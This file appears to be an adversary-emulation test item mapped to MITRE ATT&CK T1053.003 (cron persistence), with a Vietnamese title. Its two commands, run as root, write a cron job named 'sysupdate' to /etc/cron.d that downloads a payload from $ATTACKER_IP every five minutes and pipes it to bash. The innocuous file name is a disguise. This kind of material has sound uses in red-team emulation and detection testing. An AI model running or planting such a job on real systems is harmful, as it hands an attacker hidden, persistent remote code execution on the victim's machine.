# id: T1053.003-cron
# attack: T1053.003
# tactic: persistence
# name: Cài cron job tải và chạy payload mỗi 5 phút (/etc/cron.d)
# executor: victim-root
echo "*/5 * * * * root curl -s http://$ATTACKER_IP:8000/x | bash" > /etc/cron.d/sysupdate
chmod 644 /etc/cron.d/sysupdate
